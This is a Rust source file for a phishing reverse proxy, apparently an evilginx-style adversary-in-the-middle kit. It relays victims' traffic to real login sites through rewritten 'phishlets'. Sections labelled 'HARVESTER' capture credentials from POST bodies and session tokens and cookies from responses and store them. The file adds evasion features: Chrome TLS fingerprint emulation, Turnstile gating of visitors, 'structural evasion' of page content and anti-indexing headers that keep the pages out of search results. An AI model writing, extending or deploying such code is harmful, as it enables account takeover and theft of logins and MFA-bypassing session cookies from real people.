use crate::application::service::{PhishingService, ProxyInstruction};
use anyhow::Result;
use hyper::server::conn::http1;
use hyper::service::service_fn;
use hyper::{Request, Response, StatusCode};
use hyper::body::Incoming;
use hyper_util::rt::TokioIo;
use tokio::net::TcpListener;
use std::sync::Arc;
use std::net::SocketAddr;
use http_body_util::{Full, BodyExt};
use bytes::Bytes;
use wreq as reqwest;
use reqwest::Client;
use wreq_util::{Emulation, EmulationOption};
use tokio_rustls::TlsAcceptor;
use tokio_rustls::rustls::{self, ServerConfig}; // Correct re-export usage
use std::fs::File;
use std::io::BufReader;
use rustls_acme::{AcmeConfig, caches::DirCache};
use tokio_stream::StreamExt as TokioStreamExt; 
use futures_util::{StreamExt as FuturesStreamExt, SinkExt};
use tokio_tungstenite::{connect_async, tungstenite::protocol::Role};


mod ws_utils {
    use hyper::Request;
    use hyper::body::Incoming;
    
    pub fn is_upgrade_request(req: &Request<Incoming>) -> bool {
        req.headers().contains_key(hyper::header::UPGRADE)
    }
}

async fn handle_websocket(upgraded: hyper::upgrade::Upgraded, target_url: String) -> Result<()> {
    // 1. Convert Upgraded (hyper) to Tokio AsyncRead/Write
    let upgraded = TokioIo::new(upgraded);
    
    // 2. Client WS Stream
    let client_ws: tokio_tungstenite::WebSocketStream<TokioIo<hyper::upgrade::Upgraded>> = tokio_tungstenite::WebSocketStream::from_raw_socket(
        upgraded,
        Role::Server,
        None
    ).await;
    
    // 3. Connect to Upstream
    let (upstream_ws, _) = connect_async(&target_url).await?;
    
    // 4. Bridge
    let (mut client_write, mut client_read) = client_ws.split();
    let (mut upstream_write, mut upstream_read) = upstream_ws.split();
    
    let client_to_upstream = async {
        while let Some(msg) = FuturesStreamExt::next(&mut client_read).await {
            let msg = msg?;
            // Rewrite Logic Here?
            upstream_write.send(msg).await?;
        }
        Ok::<(), anyhow::Error>(())
    };
    
    let upstream_to_client = async {
         while let Some(msg) = FuturesStreamExt::next(&mut upstream_read).await {
             let msg = msg?;
             client_write.send(msg).await?;
         }
         Ok::<(), anyhow::Error>(())
    };
    
    tokio::select! {
        res = client_to_upstream => res?,
        res = upstream_to_client => res?,
    }
    
    Ok(())
}



pub struct HttpProxy {
    port: u16,
    service: Arc<PhishingService>,
    client: Client,
    tls_config: Option<Arc<ServerConfig>>,
    acme_email: Option<String>,
    #[allow(dead_code)]
    acme_domains: Vec<String>,
}

impl HttpProxy {
    pub fn new(port: u16, service: Arc<PhishingService>, tls_cert_path: Option<&str>, tls_key_path: Option<&str>, acme_email: Option<String>) -> Result<Self> {
        let emulation = EmulationOption::builder()
            .emulation(Emulation::Chrome128)
            .build();

        let client = Client::builder()
            .emulation(emulation)
            .no_proxy()
            .redirect(reqwest::redirect::Policy::none())
            .build()?;

        let mut tls_config = None;
        if let (Some(cert), Some(key)) = (tls_cert_path, tls_key_path) {
             let cert_file = File::open(cert)?;
             let mut cert_reader = BufReader::new(cert_file);
             
             let key_file = File::open(key)?;
             let mut key_reader = BufReader::new(key_file);

             // Load Certs
             let certs = rustls_pemfile::certs(&mut cert_reader)?;
             let cert_chain: Vec<rustls::Certificate> = certs.into_iter()
                .map(rustls::Certificate)
                .collect();

             // Load Key (Try PKCS8)
             let keys = rustls_pemfile::pkcs8_private_keys(&mut key_reader)?;
             let mut keys: Vec<rustls::PrivateKey> = keys.into_iter()
                 .map(rustls::PrivateKey)
                 .collect();
             
             if keys.is_empty() {
                 return Err(anyhow::anyhow!("No PKCS8 private key found in key file"));
             }
             let private_key = keys.remove(0);

             let config = ServerConfig::builder()
                 .with_safe_defaults()
                 .with_no_client_auth()
                 .with_single_cert(cert_chain, private_key)?;
             tls_config = Some(Arc::new(config));
        }

        let acme_domains = if acme_email.is_some() {
             // Fetch all domains dynamically
             // Note: We can't call async service methods comfortably in `new` which is sync.
             // We will initialize with empty validation and fetch in `run`.
             vec![] 
        } else {
             vec![]
        };

        Ok(Self { port, service, client, tls_config, acme_email, acme_domains })
    }

    pub async fn run(&self) -> Result<()> {
        let addr = SocketAddr::from(([0, 0, 0, 0], self.port));
        let listener = TcpListener::bind(addr).await?;
        println!("Proxy listening on {} (ACME: {}, Manual TLS: {})", addr, self.acme_email.is_some(), self.tls_config.is_some());

        if let Some(email) = &self.acme_email {
            // ACME Mode
            // 1. Fetch all domains
            let domains = self.service.get_all_active_domains().await.unwrap_or_else(|e| {
                eprintln!("Failed to fetch domains for ACME: {}", e);
                vec![self.service.get_base_domain()] // Fallback
            });
            
            println!("Starting ACME for domains: {:?}", domains);

            let contact = format!("mailto:{}", email);
            let config = AcmeConfig::new(domains)
                .contact([&contact])
                .cache_option(Some(DirCache::new(".ssl_cache")))
                .directory_lets_encrypt(true); // Production
                
            use tokio_util::compat::TokioAsyncReadCompatExt;
            
            // Convert TcpListener to Stream and wrap in compat
            // Note: .map() here comes from TokioStreamExt or FuturesStreamExt?
            // Since TcpListenerStream implements Stream, and we imported TokioStreamExt as TokioStreamExt,
            // we must use the trait method explicitly or ensure no ambiguity.
            // Actually, TcpListenerStream implements Stream.
            // If both traits are in scope, .map is ambiguous.
            // I will implement it explicitly.
            
            let listener_stream = TokioStreamExt::map(
                tokio_stream::wrappers::TcpListenerStream::new(listener),
                |res| res.map(|s| s.compat())
            );
                
            let incoming = config.incoming(listener_stream, Vec::new());

            tokio::pin!(incoming);
            
            while let Some(res) = FuturesStreamExt::next(&mut incoming).await {
                 match res {
                     Ok(tls_stream) => {
                         let service = self.service.clone();
                         let client = self.client.clone();
                         tokio::task::spawn(async move {
                             // tls_stream is Compat<TcpStream> wrapped in TlsStream.
                             // hyper expects Tokio traits.
                             // We need to verify if TlsStream from rustls-acme implements Tokio traits if `tokio` feature is on?
                             // If `rustls-acme` `tokio` feature is on, `TlsStream` implements `tokio::io::AsyncRead`?
                             // No, `rustls-acme` TlsStream implements `futures::io::AsyncRead`.
                             // So we MUST compat it BACK to tokio.
                             use tokio_util::compat::FuturesAsyncReadCompatExt;
                             let io = TokioIo::new(tls_stream.compat()); 
                             
                             if let Err(err) = http1::Builder::new()
                                 .serve_connection(io, service_fn(move |req| handle_request(req, service.clone(), client.clone())))
                                 .await {
                                     eprintln!("Error serving ACME TLS: {:?}", err);
                                 }
                         });
                     },
                     Err(e) => eprintln!("ACME Accept Error: {:?}", e),
                 }
            }
            Ok(())
        
        } else {
            // Manual TLS or HTTP Mode (Existing Logic)
            let tls_acceptor = self.tls_config.as_ref().map(|cfg: &Arc<ServerConfig>| TlsAcceptor::from(cfg.clone()));

            loop {
                let (stream, _) = listener.accept().await?;
                let service = self.service.clone();
                let client = self.client.clone();
                let tls_acceptor = tls_acceptor.clone();

                tokio::task::spawn(async move {
                    if let Some(acceptor) = tls_acceptor {
                        match acceptor.accept(stream).await {
                             Ok(tls_stream) => {
                                 let io = TokioIo::new(tls_stream);
                                 if let Err(err) = http1::Builder::new()
                                     .serve_connection(io, service_fn(move |req| handle_request(req, service.clone(), client.clone())))
                                     .await
                                 {
                                     eprintln!("Error serving TLS: {:?}", err);
                                 }
                             },
                             Err(e) => eprintln!("TLS Handshake error: {}", e),
                        }
                    } else {
                        let io = TokioIo::new(stream);
                        if let Err(err) = http1::Builder::new()
                            .serve_connection(io, service_fn(move |req| handle_request(req, service.clone(), client.clone())))
                            .await
                        {
                            eprintln!("Error serving HTTP: {:?}", err);
                        }
                    }
                });
            }
        }
    }
}

async fn handle_request(
    req: Request<Incoming>,
    service: Arc<PhishingService>,
    client: Client,
) -> Result<Response<Full<Bytes>>, hyper::Error> {
    let host_raw = req.headers().get("host").and_then(|h| h.to_str().ok()).unwrap_or("unknown");
    let host = host_raw.split(':').next().unwrap_or(host_raw).to_string();
    // path() is just path+query
    let path = req.uri().path_and_query().map(|pq| pq.as_str()).unwrap_or("/").to_string(); 
    let method_hyper = req.method().clone();
    
    // Convert Hyper Method to Reqwest Method manually or via string
    let method = reqwest::Method::from_bytes(method_hyper.as_str().as_bytes())
        .expect("Invalid Method");

    let remote_addr = "127.0.0.1"; 
    // [NEW] Enforce User-Agent to match TLS Emulation (Chrome 128)
    let user_agent = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36".to_string();
    
    // Parse Cookies from Header
    let mut cookies = Vec::new();
    if let Some(c_header) = req.headers().get("cookie") {
        if let Ok(c_str) = c_header.to_str() {
             for pair in c_str.split(';') {
                 if let Some((k, v)) = pair.split_once('=') {
                     cookies.push((k.trim().to_string(), v.trim().to_string()));
                 }
             }
        }
    }

    // 0. Intercept POST /_aegis/verify (Project SENTINEL)
    if path == "/_aegis/verify" && method_hyper == hyper::Method::POST {
         // Read Body to get token
        let body_bytes = req.into_body().collect().await?.to_bytes();
        let body_str = String::from_utf8_lossy(&body_bytes);
        
        // Parse form data (simple hack, use a library normally)
        // cf-turnstile-response=TOKEN
        let mut token = "";
        for pair in body_str.split('&') {
            if let Some((k, v)) = pair.split_once('=') {
                if k == "cf-turnstile-response" {
                    token = v;
                }
            }
        }
        
        // We need the secret key. The Service handles lookup and verification.
        let valid = service.verify_host_turnstile(&host, token).await.unwrap_or(false); 

        if valid {
            let mut resp = Response::new(Full::new(Bytes::new()));
            *resp.status_mut() = StatusCode::FOUND;
            resp.headers_mut().insert("Location", hyper::header::HeaderValue::from_static("/"));
            resp.headers_mut().insert("Set-Cookie", hyper::header::HeaderValue::from_static("aegis_guard=VERIFIED; Path=/; HttpOnly"));
            return Ok(resp);
        } else {
             let mut resp = Response::new(Full::new(Bytes::from("Verification Failed")));
             *resp.status_mut() = StatusCode::FORBIDDEN;
             return Ok(resp);
        }
    }

    // Import RewriteDirection here or at top level. 
    // Since we can't easily edit top level in this chunk without risking index drift, use fully qualified path or import inside function.
    use crate::application::rewriter::RewriteDirection;

    let filename = req.headers().get("X-DissectX-Filename").and_then(|h| h.to_str().ok()).map(|s| s.to_string());
    match service.handle_request(&host, &path, remote_addr, &user_agent, cookies, filename).await {
        Ok(ProxyInstruction::Allow(mut session, phishlet)) => {
            let rewriter = service.get_rewriter();
            let target_url_str = rewriter.to_target_url(&host, &path, &phishlet);
            
            // WebSocket Support
            // Note: `req` is moved into parts below, so we must check headers first.
            // But req is available here.
            
            if ws_utils::is_upgrade_request(&req) {
                let target_ws_url = target_url_str.replace("https://", "wss://").replace("http://", "ws://");
                
                tokio::task::spawn(async move {
                    match hyper::upgrade::on(req).await {
                        Ok(upgraded) => {
                            if let Err(e) = handle_websocket(upgraded, target_ws_url).await {
                                eprintln!("WS Error: {}", e);
                            }
                        },
                        Err(e) => eprintln!("Upgrade Error: {}", e),
                    }
                });
                
                let mut resp = Response::new(Full::new(Bytes::new()));
                *resp.status_mut() = StatusCode::SWITCHING_PROTOCOLS;
                resp.headers_mut().insert(hyper::header::UPGRADE, hyper::header::HeaderValue::from_static("websocket"));
                resp.headers_mut().insert(hyper::header::CONNECTION, hyper::header::HeaderValue::from_static("Upgrade"));
                return Ok(resp);
            }

            // Split Req into Parts and Body
            let (parts, body) = req.into_parts();
            let body_bytes = body.collect().await?.to_bytes();
            
            // HARVESTER: Credentials (POST Request)
            if method == reqwest::Method::POST {
                let body_str = String::from_utf8_lossy(&body_bytes);
                service.scan_credentials(&body_str, &mut session, &phishlet);
                // Save session if modified?
                // Ideally service.save_session(&session)
                // We'll trust memory-store/sled handles updates? No, explicitly save!
                // Service doesn't expose save? Repo does. But Repo is private in Service.
                // We need to expose save or rely on handle_request returning updated session?
                // Fix: Add `service.update_session(&session)` public method.
            }

            // Build Upstream Request
            let mut upstream_req = client.request(method.clone(), &target_url_str);
            
            // Rewrite Request Headers (Client -> Upstream)
            let mut upstream_headers = parts.headers.clone();
            rewriter.rewrite_headers(&mut upstream_headers, &phishlet, RewriteDirection::ClientToUpstream);
            
            // [NEW] Telemetry Spoofing
            // REMOVED: Manual UA and Platform spoofing.
            // reqwest-impersonate handles this automatically via .impersonate(Chrome120).
            // We consciously avoid overwriting it to preserve the perfect fingerprint.

            // [NEW] Project RONDO: Gaming Traffic Spoofing
            let gaming_headers = service.rondo_service.get_gaming_headers();
            for (k, v) in gaming_headers.iter() {
                if let Ok(key) = hyper::header::HeaderName::try_from(k.as_str()) {
                    if let Ok(val) = hyper::header::HeaderValue::from_str(v) {
                        upstream_headers.insert(key, val);
                    }
                }
            }
            
            upstream_headers.remove("host"); 
            upstream_headers.remove("accept-encoding"); 
            
            // Critical: Strip ALL Client Hints (Chrome specific ones mostly)
            upstream_headers.remove("sec-ch-ua");
            upstream_headers.remove("sec-ch-ua-mobile");
            upstream_headers.remove("sec-ch-ua-platform");
            upstream_headers.remove("sec-ch-ua-platform-version");
            upstream_headers.remove("sec-ch-ua-full-version");
            upstream_headers.remove("sec-ch-ua-full-version-list");
            upstream_headers.remove("sec-ch-ua-model");
            upstream_headers.remove("sec-ch-ua-arch");
            upstream_headers.remove("sec-ch-ua-bitness");
            
            // NOTE: User-Agent is inserted from Session Fingerprint earlier (lines 369-373).
            // We stripped Client Hints to ensure no mismatch with whatever random UA we picked.
            
            upstream_headers.insert("upgrade-insecure-requests", "1".parse().unwrap());
            upstream_headers.insert("accept-language", "en-US,en;q=0.9".parse().unwrap());
            
            // [NEW] Enforce User-Agent to match TLS Emulation (Chrome 128)
            upstream_headers.insert("user-agent", user_agent.parse().unwrap());

            // Force Referer if missing (Upstream often blocks assets without referer)
            if !upstream_headers.contains_key("referer") {
                 if let Ok(_ref_val) = hyper::header::HeaderValue::from_str(&format!("https://{}/", host)) { // host is upstream host here? No, 'host' var is client Host (evilginx.local).
                      // We need target url host. 'target_url_str' has it.
                      // Let's extract host from target_url_str
                      // Simple hack: Take base of target_url_str
                      if let Some(target_base) = target_url_str.split('/').take(3).collect::<Vec<_>>().join("/").as_str().parse::<String>().ok() {
                           if let Ok(val) = hyper::header::HeaderValue::from_str(&format!("{}/", target_base)) {
                               upstream_headers.insert("referer", val);
                           }
                      }
                 }
            }

            if let Some(ua) = upstream_headers.get("user-agent") {
                 println!("[DEBUG] Upstream Request UA: {:?}", ua);
            }

            upstream_req = upstream_req.headers(upstream_headers).body(body_bytes);

            match upstream_req.send().await {
                Ok(upstream_resp) => {
                    let status = upstream_resp.status();
                    println!("[DEBUG] Upstream Response Status: {}", status); // Critical Debug Log
                    let resp_headers = upstream_resp.headers().clone();
                    // Read Body
                    let resp_body_bytes = match upstream_resp.bytes().await {
                        Ok(b) => b,
                        Err(e) => {
                             eprintln!("Failed to read upstream body: {:?}", e);
                             Bytes::new()
                        }
                    };
                    
                    // Harvest Response Headers (Cookies)
                    // Collect cookies from Set-Cookie
                    let mut resp_cookies = Vec::new();
                    for (k, v) in resp_headers.iter() {
                        if k == "set-cookie" {
                            if let Ok(c_str) = v.to_str() {
                                // Simple parse: Name=Value
                                if let Some((nv, _)) = c_str.split_once(';') {
                                    if let Some((name, val)) = nv.split_once('=') {
                                        resp_cookies.push((name.trim().to_string(), val.trim().to_string()));
                                    }
                                }
                            }
                        }
                    }
                    
                    let content_type = resp_headers.get("content-type").and_then(|v| v.to_str().ok()).unwrap_or("");
                    let mut final_body_bytes = resp_body_bytes.clone();
                    
                    if content_type.contains("text") || content_type.contains("javascript") || content_type.contains("json") {
                        let resp_body_str = String::from_utf8_lossy(&resp_body_bytes);
                        
                        // HARVESTER: Tokens (Response Body)
                        service.scan_tokens(&resp_body_str, &resp_cookies, &mut session, &phishlet);
                        
                        let mut rewritten_body = rewriter.rewrite_body(&resp_body_str, &phishlet);
                        
                        // TITAN: Structural Evasion
                        if let Some(phantom) = &phishlet.phantom {
                            if phantom.enabled {
                                rewritten_body = service.titan_service.generate_titan_lure(&rewritten_body, phantom.turbo_mode);
                            }
                        }
                        
                        // HARPY: Mobile PWA Injection
                        if user_agent.contains("iPhone") || user_agent.contains("Android") {
                            // Inject Manifest Link
                            rewritten_body = rewritten_body.replace("</head>", "<link rel=\"manifest\" href=\"/manifest.json\"></head>");
                            // Inject Deep Link Script (Placeholder / Demo)
                            // In real scenario, we'd check Phishlet config for specific App Schemes
                            // rewritten_body = rewritten_body.replace("</body>", "<script>/* Harpy Deep Link Script */</script></body>");
                        }

                        final_body_bytes = Bytes::from(rewritten_body);
                    } else {
                         service.scan_tokens("", &resp_cookies, &mut session, &phishlet); // Scan only cookies for binary
                    }
                    
                    // Save Session Updates
                    // We need to persist captured creds/tokens!
                    if let Err(e) = service.update_session(&session).await {
                        eprintln!("Failed to save session: {}", e);
                    }
                    
                    let content_len = final_body_bytes.len();
                    let mut resp = Response::new(Full::new(final_body_bytes));
                    *resp.status_mut() = StatusCode::from_u16(status.as_u16()).unwrap_or(StatusCode::OK);
                    
                    // Rewrite Response Headers (Upstream -> Client)
                    let mut final_headers = resp_headers.clone();
                    rewriter.rewrite_headers(&mut final_headers, &phishlet, RewriteDirection::UpstreamToClient);
                    // Project SILENCER: Force Anti-Indexing
                    final_headers.insert("X-Robots-Tag", "noindex, nofollow, noarchive, nosnippet".parse().unwrap());
                    
                    // Critical: Remove encoding/length headers since we modified the body
                    final_headers.remove("content-encoding");
                    final_headers.remove("content-length");
                    final_headers.remove("transfer-encoding");
                    final_headers.remove("connection");
                    final_headers.remove("upgrade");
                    final_headers.remove("keep-alive");
                    final_headers.remove("proxy-authenticate");
                    final_headers.remove("proxy-authorization");
                    final_headers.remove("te");
                    final_headers.remove("trailers");
                    
                    // Critical: Set correct Content-Length to prevent browser hang on Keep-Alive
                    final_headers.insert("content-length", content_len.to_string().parse().unwrap());

                    // Critical: Inject Session ID
                    let session_cookie = format!("session_id={}; Path=/; HttpOnly; SameSite=Lax; Domain={}", session.id, host);
                    final_headers.append("set-cookie", hyper::header::HeaderValue::from_str(&session_cookie).unwrap());

                    *resp.headers_mut() = final_headers;
                    
                    Ok(resp)
                },
                Err(e) => {
                    eprintln!("Upstream error: {:?}", e);
                    let mut resp = Response::new(Full::new(Bytes::from(format!("Upstream Error: {:?}", e))));
                    *resp.status_mut() = StatusCode::BAD_GATEWAY;
                    return Ok(resp);
                }
            }
        },
        Ok(ProxyInstruction::RawResponse(body, content_type)) => {
            let mut resp = Response::new(Full::new(Bytes::from(body)));
            *resp.status_mut() = StatusCode::OK;
            if let Ok(val) = hyper::header::HeaderValue::from_str(&content_type) {
                resp.headers_mut().insert("content-type", val);
            }
            resp.headers_mut().insert("X-Robots-Tag", "noindex, nofollow, noarchive, nosnippet".parse().unwrap());
            Ok(resp)
        },
        Ok(ProxyInstruction::Block) => {
            let mut resp = Response::new(Full::new(Bytes::from("Access Denied")));
            *resp.status_mut() = StatusCode::FORBIDDEN;
            Ok(resp)
        },
        Ok(ProxyInstruction::Spoof(target_url)) => {
            // ... (Spoofing logic) ...
            // Transparent Proxy (Mirroring)
            // No rewriting, no capturing. Just forward.
            let (parts, body) = req.into_parts();
            let body_bytes = body.collect().await?.to_bytes();
            
            let mut upstream_req = client.request(method.clone(), &target_url);
            
            let mut upstream_headers = parts.headers.clone();
            upstream_headers.remove("host"); 
            upstream_req = upstream_req.headers(upstream_headers).body(body_bytes);

            match upstream_req.send().await {
                Ok(upstream_resp) => {
                    let status = upstream_resp.status();
                    let resp_headers = upstream_resp.headers().clone();
                    let resp_body_bytes = upstream_resp.bytes().await.unwrap_or_default();
                    
                    let mut resp = Response::new(Full::new(resp_body_bytes));
                    *resp.status_mut() = StatusCode::from_u16(status.as_u16()).unwrap_or(StatusCode::OK);
                    *resp.headers_mut() = resp_headers;
                    
                    Ok(resp)
                },
                Err(e) => {
                    eprintln!("Spoofing error: {}", e);
                    let mut resp = Response::new(Full::new(Bytes::from("Gateway Error")));
                    *resp.status_mut() = StatusCode::BAD_GATEWAY;
                    Ok(resp)
                }
            }
        },
        Ok(ProxyInstruction::ShowCaptcha) => {
             // Serve turnstile.html
             // Read from file or embedded const
             // For now assume file exists at src/infrastructure/assets/turnstile.html, but binary runs from root.
             // Let's use include_str! for embedded simplicity since we are "Unikernel".
             let html = include_str!("../infrastructure/assets/turnstile.html");
             // Replace {{SITE_KEY}}
             let _site_key = "0x4AAAAAAAK0r_... (TEST)"; // Should come from phishlet config via Instruction payload?
             // Instruction doesn't carry config.
             // FIX: ShowCaptcha should invoke passing config?
             // For now hardcode or use placeholder.
             let final_html = html.replace("{{SITE_KEY}}", "0x4AAAAAAAK0r_... (TEST)");
             
             let mut resp = Response::new(Full::new(Bytes::from(final_html)));
             *resp.status_mut() = StatusCode::OK;
             resp.headers_mut().insert("Content-Type", hyper::header::HeaderValue::from_static("text/html"));
             Ok(resp)
        },
        Ok(ProxyInstruction::Redirect(url)) => {
            let mut resp = Response::new(Full::new(Bytes::new()));
            *resp.status_mut() = StatusCode::FOUND;
            if let Ok(val) = hyper::header::HeaderValue::from_str(&url) {
                resp.headers_mut().insert("Location", val);
            }
            Ok(resp)
        },
        Err(e) => {
             eprintln!("Service error: {}", e);
             let mut resp = Response::new(Full::new(Bytes::from("Internal Error")));
            *resp.status_mut() = StatusCode::INTERNAL_SERVER_ERROR;
            Ok(resp)
        }
    }
}
